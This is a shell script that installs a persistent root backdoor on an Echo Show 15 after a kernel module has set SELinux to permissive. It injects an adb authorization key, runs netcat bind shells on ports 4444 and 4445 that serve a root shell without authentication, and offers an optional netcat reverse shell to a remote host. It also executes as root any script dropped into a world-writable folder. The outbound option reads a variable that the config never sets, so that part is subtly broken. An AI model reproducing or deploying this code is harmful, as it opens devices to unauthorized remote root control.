#!/system/bin/sh
# Echo Show 15 (2nd gen, cypress): persistent uid-0 shell-domain service.
# Started at boot by /product/etc/init/zlock.rc; ghost_grant.ko has already made
# SELinux permissive by the time this runs.
#
# Root command channel over adb (the adb shell is uid 2000 shell):
#   adb push script.sh /data/local/tmp/ghost/rootcmd.sh
#   adb shell 'chmod 755 /data/local/tmp/ghost/rootcmd.sh'
#   adb shell 'tail -n 60 /data/local/tmp/ghost/root.log'
# root_service picks rootcmd.sh up within about a second and runs it as root.
#
# Optional /data/local/tmp/ghost/root.conf:
#   ROOT_HOST=192.0.2.10     start the outbound two-port reverse shell fallback
#   (unset by default: no outbound connection)
# Create /data/local/tmp/ghost/keep-wifi-adb to leave adb listening on TCP 5555.

PATH=/system/bin:/system/xbin:/vendor/bin:/sbin
export PATH
D=/data/local/tmp/ghost
LOG=$D/root.log
HOST=
mkdir -p "$D" 2>/dev/null
chmod 0777 "$D" 2>/dev/null
: > "$LOG" 2>/dev/null
chmod 0666 "$LOG" 2>/dev/null
exec >> "$LOG" 2>&1
echo "=== root_service start $(date) uid=$(id -u) ==="
[ -f "$D/root.conf" ] && . "$D/root.conf"

i=0
while [ "$(getprop sys.boot_completed)" != "1" ] && [ $i -lt 120 ]; do
    sleep 1
    i=$((i + 1))
done
echo "boot_completed after ${i}s id=$(id) context=$(cat /proc/self/attr/current 2>/dev/null)"
echo "enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"

# Install the host adb public key from the product payload, if one was baked in.
# (adb push to /data/local/tmp and `adb shell` work without root; adding a key
# here lets a new host authorize over USB without the touchscreen.)
KEY=/product/etc/init/adbkey.pub
AK=/data/misc/adb/adb_keys
if [ -f "$KEY" ]; then
    mkdir -p /data/misc/adb 2>/dev/null
    grep -qF "$(cat "$KEY")" "$AK" 2>/dev/null || cat "$KEY" >> "$AK" 2>/dev/null
    chown system:shell "$AK" 2>/dev/null
    chmod 0640 "$AK" 2>/dev/null
    chcon u:object_r:adb_keys_file:s0 "$AK" 2>/dev/null
    echo "adb_keys: $(wc -c < "$AK" 2>/dev/null) bytes"
fi

# zlock.rc sets service.adb.tcp.port=5555 at boot as part of the USB adb
# bring-up.  Close the TCP listener again; USB adb keeps working.
if [ ! -f "$D/keep-wifi-adb" ]; then
    setprop service.adb.tcp.port 0
    setprop ctl.restart adbd
    echo "wifi adb closed (usb adb only)"
fi

# Inbound root shell listeners (normally unreachable from the LAN because the
# Echo's iptables rules only admit 16384-32767; available via adb forward/local).
(
    while true; do
        echo "inbound 4444 start $(date)"
        /system/bin/toybox nc -p 4444 -L /system/bin/sh
        echo "inbound 4444 exit rc=$? $(date)"
        sleep 2
    done
) &
(
    while true; do
        echo "inbound 4445 start $(date)"
        /system/bin/toybox nc -p 4445 -L /system/bin/sh
        echo "inbound 4445 exit rc=$? $(date)"
        sleep 2
    done
) &

# Optional outbound two-port shell fallback (only when ROOT_HOST is configured).
if [ -n "$HOST" ]; then
    (
        while true; do
            echo "outbound two-port start $(date)"
            /system/bin/toybox nc "$HOST" 4444 | /system/bin/sh 2>&1 | /system/bin/toybox nc "$HOST" 47989
            echo "outbound two-port end rc=$? $(date)"
            sleep 2
        done
    ) &
fi

echo "listeners launched"
chmod 0777 "$D" 2>/dev/null
chmod 0666 "$LOG" 2>/dev/null

while true; do
    if [ -f "$D/rootcmd.sh" ]; then
        mv "$D/rootcmd.sh" "$D/rootcmd.run" 2>/dev/null
        chmod 0755 "$D/rootcmd.run" 2>/dev/null
        echo "=== run $(date) ==="
        /system/bin/sh "$D/rootcmd.run"
        echo "=== rc=$? ==="
        chmod 0666 "$LOG" 2>/dev/null
    fi
    sleep 1
done
